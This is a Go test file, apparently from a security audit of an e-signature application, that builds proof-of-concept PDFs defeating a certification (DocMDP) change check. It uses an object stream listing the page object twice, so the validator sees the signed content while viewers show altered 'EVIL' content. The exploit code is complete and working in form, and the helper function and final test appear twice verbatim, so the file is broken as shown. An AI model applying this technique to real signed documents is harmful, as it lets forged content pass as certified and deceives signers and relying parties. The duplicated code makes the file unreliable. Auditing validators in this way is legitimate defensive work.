package changes_test
// Object-stream member-resolution bypass of the DocMDP changes check (PR 10, head 4365364).
//
// Place in internal/changes/ and run:
//   go test ./internal/changes -run 'TestZZObjStm|TestZZWhichMember' -v
//
// objstm-f3index.pdf: an update appended after a P=1 certification whose
// object stream lists the page dictionary (object 3) twice — a benign member
// at in-stream index 0 and an evil one (pointing /Contents at new "EVIL"
// content) at index 1 — with the cross-reference stream's type-2 entry for
// object 3 naming index 1. digitorus/pdf resolves object 3 to the benign
// index-0 member (scanning the ObjStm header for the first "3"), so the
// changes check sees no change (verdict none); PDF.js honours the xref index
// and shows the evil content. shape.go accepts the file: it does not parse an
// object stream's members. objstm-page/dup are controls the classifier catches.


import (
	"bytes"
	"fmt"
	"os"
	"regexp"
	"sort"
	"strconv"
	"testing"

	"github.com/Refulgo/esign-app/internal/changes"
	"github.com/Refulgo/esign-app/internal/pdfsig"
	"github.com/Refulgo/esign-app/internal/testutil"
)

const objDir = "/tmp/refulgo-audit/pass9"

func strm(s string) string { return fmt.Sprintf("<< /Length %d >>\nstream\n%s\nendstream", len(s), s) }

func pushRow(rows *[]byte, t, f2, f3 int) {
	*rows = append(*rows, byte(t), byte(f2>>16), byte(f2>>8), byte(f2), byte(f3>>8), byte(f3))
}

func cleanBase() []byte {
	var b bytes.Buffer
	b.WriteString("%PDF-1.7\n")
	objs := []string{
		"<< /Type /Catalog /Pages 2 0 R >>",
		"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
		"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>",
		strm("BT /F1 18 Tf 72 760 Td (What the signer saw) Tj ET"),
		"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
	}
	off := make([]int, 7)
	for i, o := range objs {
		off[i+1] = b.Len()
		fmt.Fprintf(&b, "%d 0 obj\n%s\nendobj\n", i+1, o)
	}
	x := b.Len()
	var rows []byte
	pushRow(&rows, 0, 0, 65535)
	for i := 1; i <= 5; i++ {
		pushRow(&rows, 1, off[i], 0)
	}
	pushRow(&rows, 1, x, 0)
	fmt.Fprintf(&b, "6 0 obj\n<< /Type /XRef /Size 7 /W [1 3 2] /Root 1 0 R /Length %d >>\nstream\n", len(rows))
	b.Write(rows)
	b.WriteString("\nendstream\nendobj\n")
	fmt.Fprintf(&b, "startxref\n%d\n%%%%EOF\n", x)
	return b.Bytes()
}

func lastStartxref(d []byte) int64 {
	m := regexp.MustCompile(`startxref\s+(\d+)`).FindAllSubmatch(d, -1)
	n, _ := strconv.ParseInt(string(m[len(m)-1][1]), 10, 64)
	return n
}

func objStm(members map[int]string, order []int) string {
	var hdr, body bytes.Buffer
	for _, n := range order {
		fmt.Fprintf(&hdr, "%d %d ", n, body.Len())
		body.WriteString(members[n])
		body.WriteByte(' ')
	}
	data := hdr.String() + body.String()
	return fmt.Sprintf("<< /Type /ObjStm /N %d /First %d /Length %d >>\nstream\n%s\nendstream", len(order), hdr.Len(), len(data), data)
}

func xrefStreamUpdate(base []byte, xnum, root int, bodies map[int]string, order []int, entries map[int][3]int64) []byte {
	d := append(bytes.Clone(base), '\n')
	prev := lastStartxref(base)
	off := map[int]int{}
	for _, n := range order {
		off[n] = len(d)
		d = append(d, fmt.Sprintf("%d 0 obj\n%s\nendobj\n", n, bodies[n])...)
	}
	for n, o := range off {
		if e, ok := entries[n]; ok && e[0] == 1 {
			entries[n] = [3]int64{1, int64(o), 0}
		}
	}
	xoff := len(d)
	entries[xnum] = [3]int64{1, int64(xoff), 0}
	var nums []int
	for n := range entries {
		nums = append(nums, n)
	}
	sort.Ints(nums)
	size := nums[len(nums)-1] + 1
	var rows []byte
	index := ""
	for _, n := range nums {
		e := entries[n]
		pushRow(&rows, int(e[0]), int(e[1]), int(e[2]))
		index += fmt.Sprintf("%d 1 ", n)
	}
	dict := fmt.Sprintf("<< /Type /XRef /Size %d /W [1 3 2] /Index [%s] /Root %d 0 R /Prev %d /Length %d >>", size, index, root, prev, len(rows))
	d = append(d, fmt.Sprintf("%d 0 obj\n%s\nstream\n", xnum, dict)...)
	d = append(d, rows...)
	d = append(d, "\nendstream\nendobj\n"...)
	d = append(d, fmt.Sprintf("startxref\n%d\n%%%%EOF\n", xoff)...)
	return d
}

func TestZZObjStm(t *testing.T) {
	os.MkdirAll(objDir, 0o755)
	pki := testutil.NewPKI(t)
	signed := pki.Sign(t, cleanBase(), testutil.SignOptions{Certify: 1, Invisible: true})
	os.WriteFile(objDir+"/objstm-signed.pdf", signed, 0o644)
	live := 10 // certification rewrites /Root to object 10

	type tc struct {
		name string
		doc  []byte
	}
	var files []tc
	page := "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 5 0 R >> >> /Contents %d 0 R >>"

	C, OS, X := 90, 91, 92
	bodiesA := map[int]string{C: strm("BT /F1 18 Tf 72 760 Td (EVIL via ObjStm page) Tj ET"), OS: objStm(map[int]string{3: fmt.Sprintf(page, C)}, []int{3})}
	entA := map[int][3]int64{C: {1, 0, 0}, OS: {1, 0, 0}, 3: {2, int64(OS), 0}}
	files = append(files, tc{"objstm-page.pdf", xrefStreamUpdate(signed, X, live, bodiesA, []int{C, OS}, entA)})

	NC, NP, NPG, NCT, OS2, X2 := 80, 81, 82, 83, 84, 85
	bodiesB := map[int]string{
		NCT: strm("BT /F1 18 Tf 72 760 Td (EVIL via new catalog) Tj ET"),
		OS2: objStm(map[int]string{
			NC:  "<< /Type /Catalog /Pages 81 0 R >>",
			NP:  "<< /Type /Pages /Kids [82 0 R] /Count 1 >>",
			NPG: "<< /Type /Page /Parent 81 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 5 0 R >> >> /Contents 83 0 R >>",
		}, []int{NC, NP, NPG}),
	}
	entB := map[int][3]int64{NCT: {1, 0, 0}, OS2: {1, 0, 0}, NC: {2, int64(OS2), 0}, NP: {2, int64(OS2), 1}, NPG: {2, int64(OS2), 2}}
	files = append(files, tc{"objstm-catalog.pdf", xrefStreamUpdate(signed, X2, NC, bodiesB, []int{NCT, OS2}, entB)})

	C2, OS3, X3 := 70, 71, 72
	bodiesC := map[int]string{
		C2:  strm("BT /F1 18 Tf 72 760 Td (EVIL dup objstm) Tj ET"),
		3:   fmt.Sprintf(page, 4),
		OS3: objStm(map[int]string{3: fmt.Sprintf(page, C2)}, []int{3}),
	}
	entC := map[int][3]int64{C2: {1, 0, 0}, OS3: {1, 0, 0}, 3: {2, int64(OS3), 0}}
	files = append(files, tc{"objstm-dup.pdf", xrefStreamUpdate(signed, X3, live, bodiesC, []int{C2, 3, OS3}, entC)})

	for _, f := range files {
		os.WriteFile(objDir+"/"+f.name, f.doc, 0o644)
		fields, err := pdfsig.Read(bytes.NewReader(f.doc), int64(len(f.doc)))
		if err != nil {
			t.Logf("%-22s READ-ERR %v", f.name, err)
			continue
		}
		var end int64
		for _, fl := range fields {
			if fl.Signed {
				end = fl.End
				break
			}
		}
		rep, err := changes.Classify(bytes.NewReader(f.doc), int64(len(f.doc)), end, changes.Policy{MDP: 1})
		if err != nil {
			t.Logf("%-22s CLASSIFY-ERR %v", f.name, err)
			continue
		}
		labels := ""
		for _, c := range rep.Changes {
			labels += " | " + c.Label
		}
		t.Logf("%-22s verdict=%s%s", f.name, rep.Verdict, labels)
	}
}

// objStm2 builds an ObjStm whose header lists num twice (index 0 then 1),
// with bodies a and b; readers that honour the xref's in-stream index pick
// by f3, those that scan the header for the first match pick index 0.
func objStm2(num int, a, b string) string {
	body := a + " " + b + " "
	hdr := fmt.Sprintf("%d 0 %d %d ", num, num, len(a)+1)
	data := hdr + body
	return fmt.Sprintf("<< /Type /ObjStm /N 2 /First %d /Length %d >>\nstream\n%s\nendstream", len(hdr), len(data), data)
}

func TestZZObjStmIndex(t *testing.T) {
	os.MkdirAll(objDir, 0o755)
	pki := testutil.NewPKI(t)
	signed := pki.Sign(t, cleanBase(), testutil.SignOptions{Certify: 1, Invisible: true})
	live := 10
	page := "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 5 0 R >> >> /Contents %d 0 R >>"
	benign := fmt.Sprintf(page, 4)
	C, OS, X := 60, 61, 62
	evil := fmt.Sprintf("<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 5 0 R >> >> /Contents %d 0 R >>", C)
	bodies := map[int]string{C: strm("BT /F1 18 Tf 72 760 Td (EVIL objstm f3 index) Tj ET"), OS: objStm2(3, benign, evil)}
	// xref: object 3 is type-2 in ObjStm OS at in-stream index 1 (the evil member).
	ent := map[int][3]int64{C: {1, 0, 0}, OS: {1, 0, 0}, 3: {2, int64(OS), 1}}
	doc := xrefStreamUpdate(signed, X, live, bodies, []int{C, OS}, ent)
	os.WriteFile(objDir+"/objstm-f3index.pdf", doc, 0o644)
	fields, _ := pdfsig.Read(bytes.NewReader(doc), int64(len(doc)))
	var end int64
	for _, fl := range fields {
		if fl.Signed {
			end = fl.End
		}
	}
	rep, err := changes.Classify(bytes.NewReader(doc), int64(len(doc)), end, changes.Policy{MDP: 1})
	if err != nil {
		t.Logf("objstm-f3index.pdf   CLASSIFY-ERR %v", err)
		return
	}
	l := ""
	for _, c := range rep.Changes {
		l += " | " + c.Label
	}
	t.Logf("objstm-f3index.pdf   verdict=%s%s", rep.Verdict, l)
}
// objStm2 builds an ObjStm whose header lists num twice (index 0 then 1),
// with bodies a and b; readers that honour the xref's in-stream index pick
// by f3, those that scan the header for the first match pick index 0.
func objStm2(num int, a, b string) string {
	body := a + " " + b + " "
	hdr := fmt.Sprintf("%d 0 %d %d ", num, num, len(a)+1)
	data := hdr + body
	return fmt.Sprintf("<< /Type /ObjStm /N 2 /First %d /Length %d >>\nstream\n%s\nendstream", len(hdr), len(data), data)
}

func TestZZObjStmIndex(t *testing.T) {
	os.MkdirAll(objDir, 0o755)
	pki := testutil.NewPKI(t)
	signed := pki.Sign(t, cleanBase(), testutil.SignOptions{Certify: 1, Invisible: true})
	live := 10
	page := "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 5 0 R >> >> /Contents %d 0 R >>"
	benign := fmt.Sprintf(page, 4)
	C, OS, X := 60, 61, 62
	evil := fmt.Sprintf("<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 5 0 R >> >> /Contents %d 0 R >>", C)
	bodies := map[int]string{C: strm("BT /F1 18 Tf 72 760 Td (EVIL objstm f3 index) Tj ET"), OS: objStm2(3, benign, evil)}
	// xref: object 3 is type-2 in ObjStm OS at in-stream index 1 (the evil member).
	ent := map[int][3]int64{C: {1, 0, 0}, OS: {1, 0, 0}, 3: {2, int64(OS), 1}}
	doc := xrefStreamUpdate(signed, X, live, bodies, []int{C, OS}, ent)
	os.WriteFile(objDir+"/objstm-f3index.pdf", doc, 0o644)
	fields, _ := pdfsig.Read(bytes.NewReader(doc), int64(len(doc)))
	var end int64
	for _, fl := range fields {
		if fl.Signed {
			end = fl.End
		}
	}
	rep, err := changes.Classify(bytes.NewReader(doc), int64(len(doc)), end, changes.Policy{MDP: 1})
	if err != nil {
		t.Logf("objstm-f3index.pdf   CLASSIFY-ERR %v", err)
		return
	}
	l := ""
	for _, c := range rep.Changes {
		l += " | " + c.Label
	}
	t.Logf("objstm-f3index.pdf   verdict=%s%s", rep.Verdict, l)
}
